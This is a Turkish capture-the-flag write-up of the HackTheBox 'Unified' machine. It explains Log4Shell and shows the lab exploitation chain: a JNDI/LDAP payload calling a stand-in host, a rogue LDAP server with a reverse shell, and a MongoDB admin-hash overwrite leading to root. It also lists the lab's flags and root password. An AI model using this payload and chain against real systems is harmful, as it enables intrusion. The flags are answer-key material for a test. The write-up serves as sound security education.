# HTB-Unified Write-up & Log4Shell

UNİFİED :

Bu yazıda Hackthebox platformundaki Unified Makinesini çözeceğiz.

Q1 : Which are the first four open ports? (İlk dört açık port hangileridir?)

Port tarama ile başlıyoruz

![](/blogs/img/htb-unified-writeup/yayin-media/image1.png)

A1 : 22,6789,8080,8443

Q2 : What is the title of the software that is running on port 8443? (8443 numaralı bağlantı noktasında çalışan yazılımın adı nedir?)

Nmap çıktısında ssl/nagios-nsca Nagios NSCA yazıyor ama aradığımız cevap bu değil, sonrasında tarayıcıdan bu porta baktığımda![](/blogs/img/htb-unified-writeup/yayin-media/image2.png)\
başlıkta UniFi Network ibaresini görüyorum.

A2 : UniFi Network

Q3 : What is the version of the software that is running? (Çalışan yazılımın sürümü nedir?)

Yine yazılım sürümü de yukarıdaki resimdeki login ekranında yazıyor

A3 : 6.4.54

Q4 : What is the CVE for the identified vulnerability? (Tespit edilen güvenlik açığına ilişkin CVE nedir?)

Bunun için internette biraz araştırma yaptıktan sonra bu zafiyetin meshur log4j (log4shell) olduğunu öğreniyorum.

A4 : CVE-2021-44228

Zafiyetin Açıklaması ve LOG4J :

1-Log4j nedir?

Uygulama geliştiricilerinin log işlemlerini kolaylaştırmak için kullanabileceği hazır kütüphaneler vardır.

Log4j, Java için geliştirilmiş böyle bir kütüphanedir.

Bir Java geliştiricisi Log4j kullanarak şu kodu yazabilir.

KOD : logger.info("Login attempt: {}", username);

Kullanıcı adı admin ise oluşan log şu şekilde olur.

INFO Login attempt: admin

Buraya kadar herhangi bir güvenlik problemi yoktur.

2-Lookup Mekanizması :

Log4j'nin sahip olduğu özelliklerden biri Lookup mekanizmasıdır.

Lookup, bir ifadenin içerisindeki özel bilgileri dinamik olarak çözümlemek için kullanılır.

Örneğin ;

\${java:version}

Bu ifadeyi çözümleyerek Java sürümü bilgisine dönüştürebilir.

Başka bir örnek ;

\${env:HOME}

Burada HOME isimli ortam değişkeninin değeri sorgulanır.

Log4Shell'in ortaya çıkmasındaki temel problem, eski Log4j sürümlerinin kullanıcıdan gelen log mesajlarındaki Lookup ifadelerini de yorumlayabilmesidir.

JNDI nedir?

JNDI (Java Naming and Directory Interface), temelinde bir API’dir. Java uygulamalarının isimler üzerinden çeşitli kaynakları bulmasına ve kullanmasına olanak sağlayan bir API'dir.

Bir Java uygulaması JNDI sayesinde şu kaynaklara erişebilir:

- Veritabanı bağlantıları

- Dizin servisleri

- Java nesneleri

- Uzak servisle

JNDI bu kaynaklara erişmek için farklı protokollerden yararlanabilir. (LDAP, RMI, DNS)

JNDI kendi başına bir güvenlik açığı değildir. Java uygulamalarında kullanılan meşru bir teknolojidir.

LDAP nedir?

LDAP (Lightweight Directory Access Protocol), bir dizin servisindeki bilgileri sorgulamak için kullanılan ağ protokolüdür.

LDAP'nin varsayılan portu 389, TLS üzerinden çalışan LDAPS'nin varsayılan portu ise 636'dır.

Exploit Aşamaları :

Öncelikle üç koşul aranır.

1.  Uygulama Log4j'nin zafiyetli bir sürümünü kullanıyor olmalıdır.

2.  Kullanıcının kontrol edebildiği veriler loglanmalıdır.

3.  İlgili JNDI Lookup mekanizması tetiklenebilmelidir.

Injection point bulunması :

Potansiyel giriş noktaları şunlar olabilir ;

- Kullanıcı adı

- Arama kutusu

- Form alanları

- HTTP header'ları

- Cookie değerleri

- JSON parametreleri

- URL parametreleri

Payload :

Örnek payload :

\${jndi:ldap://server.example:389/resource}

Bu ifadeyi parçalara ayırırsak ;

\${...} : Lookup ifadesi olduğunu belirtir.

Jndi : JNDI mekanizmasını çağırır.

ldap:// : Kullanılacak ağ protokolüdür.

server.example : Bağlantı kurulacak sunucunun adresidir.

:389 : Bağlantı kurulacak porttur.

/resource : Sorgulanacak kaynağı belirtir.

Callback alınması :

Callback, hedef sistemin kendisine verilen adrese bir geri bağlantı gerçekleştirmesidir.

Normalde web sunucusuna bağlantıyı istemci başlatır. Log4Shell tetiklendiğinde web sunucusunun kendisi harici bir sunucuya bağlantı başlatabilir.

Bu geri bağlantının gözlemlenmesine Out-of-Band (OOB) Testing denir.

HTTP yanıtında bir sonuç görünmese bile farklı bir ağ kanalı üzerinden zafiyetin tetiklendiği anlaşılabilir.

LDAP sunucusunun yanıt vermesi :

Bu noktaya kadar hedefin yalnızca bir ağ bağlantısı kurmasını sağladık.

JNDI sorgusunu alan LDAP sunucusu, Java uygulamasına bir nesne referansı döndürebilir.

Reference (referans), Java uygulamasının bir nesneyi oluşturabilmesi veya bulabilmesi için ihtiyaç duyduğu bilgileri taşır.

RCE gerçekleşmesi

RCE (Remote Code Execution), hedef sistem üzerinde uzaktan kod çalıştırabilmek anlamına gelir.

LDAP yanıtının işlenmesi sonucunda kod çalıştırılabilirse zafiyet RCE aşamasına ulaşmış olur.

Çalışan kod, Java uygulamasının sahip olduğu işletim sistemi yetkilerine sahip olur.

Bu zafiyetin en ayrıntılı açıklamasının bulunduğu şu kaynağı buraya bırakıyorum dilerseniz inceleyebilirsiniz : <https://www.sprocketsecurity.com/blog/another-log4j-on-the-fire-unifi>

Önce zafiyetin varlığını doğrulamak adına bir deneme yapıyoruz

![](/blogs/img/htb-unified-writeup/yayin-media/image3.png)

login ekranına random bir giriş denemesi yaptıktan sonra trafiği burpsuite ile yakalayıp

![](/blogs/img/htb-unified-writeup/yayin-media/image4.png)

Remember kısmına JNDI payloadımızı yerleştiriyoruz.

![](/blogs/img/htb-unified-writeup/yayin-media/image5.png)

Jndi payloadı koyduktan sonra ifadedeki ldap serverını kendi ip’miz ile değiştirdik (389 portu varsayılan LDAP portu)

Sonrasında tcpdump ile trafiği dinliyoruz ve yanıt isteğinin döndüğünü görerek zafiyetin varlığını doğrulayabiliriz. (sunucu bu satırı girdi olarak yorumluyor)

![](/blogs/img/htb-unified-writeup/yayin-media/image6.png)

Aynı şekilde wireshark’tan da doğrulayabiliriz.

![](/blogs/img/htb-unified-writeup/yayin-media/image7.png)

Q5 : What protocol does JNDI leverage in the injection? (JNDI, enjeksiyon işleminde hangi protokolü kullanır?)

A5: LDAP

Q6 : What tool do we use to intercept the traffic, indicating the attack was successful? (Saldırının başarılı olduğunu gösteren trafik yakalama işlemini gerçekleştirmek için hangi aracı kullanıyoruz?)

A6 : tcpdump

Q7 : What port do we need to inspect intercepted traffic for? (Ele geçirilen trafiği incelemek için hangi portu hedeflememiz gerekiyor?)

A7 : 389

(varsayılan LDAP portu)

Bu zafiyeti sömürmek için öncelikle JNDI payloadın tetiklendikten sonra sorgu göndereceği ve sunucunun isteğimiz doğrultusunda cevap vereceği bir LDAP Server ayağa kaldırmamız gerekiyor bunun için ise githubda bu iş için özelleştirilmiş bir tool bulunuyor. İsmi rogue-jndi,

![](/blogs/img/htb-unified-writeup/yayin-media/image8.png)

![](/blogs/img/htb-unified-writeup/yayin-media/image9.png)

maven gibi gerekli bağımlılıklar ve kütüphanelerle beraber kurduktan sonra

reverse shell açacak bash komutumuzu base64’e çeviriyoruz ( gelecek sorguya cevap vererek shell açması için)
base64'e çevirmemizin amacı komutun sistemler arasında farklı yorumlanarak sekteye uğramaması ve korunarak gitmesi için, sonrasında hedef cihazda da base64'ten decode edilecek şekilde ayarlıyoruz.

![](/blogs/img/htb-unified-writeup/yayin-media/image10.png)

Sonrasında fake LDAP serverımızı ayağa kaldırıp base64 payloadı da döndüreceği cevap şeklinde ayarladıktan sonra --hostname ile hedef cihaz ip'sini belirtip

![](/blogs/img/htb-unified-writeup/yayin-media/image11.png)

Kendi cihazımızda bir listener kurup

![](/blogs/img/htb-unified-writeup/yayin-media/image12.png)

Reverse shell’imizi almış oluyoruz

Q8 (User Flag) : Submit the flag located in the michiael user's home directory.

Sonrasında michael kullanıcısının home dizinine geçip user flag’i alıyoruz.

![](/blogs/img/htb-unified-writeup/yayin-media/image13.png)

A8 : 6ced1a6a89e666c0620cdb10262ba127

Q9 : What port is the MongoDB service running on? (MongoDB hizmeti hangi portta çalışıyor?)

Bunu öğrenmek için çalışan servislere bakmamız gerekiyor bunun için ps aux komutunu kullanıyoruz

![](/blogs/img/htb-unified-writeup/yayin-media/image14.png)

Çıktıda görebileceğimiz gibi ( --port 27117 ) portunu kullanıyor.

A9 : 27117

Q10 : What is the default database name for UniFi applications? (UniFi uygulamaları için varsayılan veritabanı adı nedir?)

Bunun için küçük bir google araması yeterli

A10 : ace

Sonrasında hedef makinedeki localde çalışan mongodb servisine bağlanıyoruz (veritabanı adı varsayılan ace)

![](/blogs/img/htb-unified-writeup/yayin-media/image15.png)

Q11 : What is the function we use to enumerate users within the database in MongoDB? (MongoDB'de veritabanı içindeki kullanıcıları listelemek için hangi işlevi kullanırız?)

A11 : db.admin.find()

Bu komutu çalıştırdıktan sonra mongodb’deki kullanıcıları görüntülüyoruz

![](/blogs/img/htb-unified-writeup/yayin-media/image16.png)

Burada administrator’e ait bilgileri görüyoruz (aşağı kısımda sistemdeki micheal gibi farklı kullanıcılar da listeleniyor), özellikle administrator parola hash’i bizim için önemli

Bu kısımdan sonra yetki yükseltmek için önümüzde 3 farklı yöntem var :

1-Administrator hash’ini kırmayı denemek (hashcat ile)

2-Admin hash’ini değiştirmek

3-Shadow admin (kendi admin kullanıcımızı) db’ye eklemek

Q12 : What is the function we use to update users within the database in MongoDB? (MongoDB'de veritabanı içindeki kullanıcıları güncellemek için hangi işlevi kullanırız?)

A12 : db.admin.update()

Admin parolasını değiştirmek için (kırmak uzun ve zahmetli) önce kendimiz bir parola hash’i yaratıyoruz ( yeni koyduğum parolam : berat123)

![](/blogs/img/htb-unified-writeup/yayin-media/image17.png)

Sonrasında bu hash satırını db.admin.update komutu ile veritabanındaki ilgili administrator satırını güncelleyerek kendi oluşturduğumuz hash ile değiştiriyoruz.

![](/blogs/img/htb-unified-writeup/yayin-media/image18.png)

Yeni hash değerini tekrardan kontrol ediyorum ve değişmiş.

![](/blogs/img/htb-unified-writeup/yayin-media/image19.png)

Daha sonra login paneline dönüp![](/blogs/img/htb-unified-writeup/yayin-media/image20.png)

admin (administrator olucak) ve berat123 password’ü ile giriş yapıyorum.

Bizi dashboard ekranı karşılıyor

![](/blogs/img/htb-unified-writeup/yayin-media/image21.png)

Daha sonra yan menüden settings \> site kısmından ssh bilgilerini görüyorum root’a bağlı

![Log4 Unifi - Configuration Options - Creds](/blogs/img/htb-unified-writeup/yayin-media/image22.png)

![](/blogs/img/htb-unified-writeup/yayin-media/image23.png)

Q13 : What is the password for the root user?

A13 : NotACrackablePassword4U2022

Daha sonra makineye ssh ile bağlanıyorum bu parolayı kullanarak

![](/blogs/img/htb-unified-writeup/yayin-media/image24.png)

Q14 : Submit the flag located in root's home directory.

![](/blogs/img/htb-unified-writeup/yayin-media/image25.png)

A14 (Root Flag) : e50bc93c75b634e4b272d2f771c33681

![](/blogs/img/htb-unified-writeup/yayin-media/image26.png)

Zafiyet neyden kaynaklanıyordu? & Çıkarımlar :

1.  Apache Log4j kütüphanesinin zafiyetli bir sürümünü kullanması (3.taraf zafiyetli yazılım veya bağımlılık)

2.  Mongodb’nin localhostta kimlik doğrulaması olmadan çalışması

3.  Normal bir kullanıcı olarak bağlandığımız localhosttaki mongodb üzerinden admin hash’ini değiştirebiliyorduk (Least Privilege-En az ayrıcalık ilkesine aykırı)

4.  Root password’unun cleartext bir şekilde dashboard panelde saklanması (kimlik bilgilerinin güvensiz saklanması)

Birden çok zafiyetin ya da yanlış yetkilendirmenin sonucu sistemde root yetkisine kadar yükselmenin bir örneğini görmüş olduk.

Sonraki Yazılarda görüşmek üzere.

-ProVeteran (Berat Öcal)
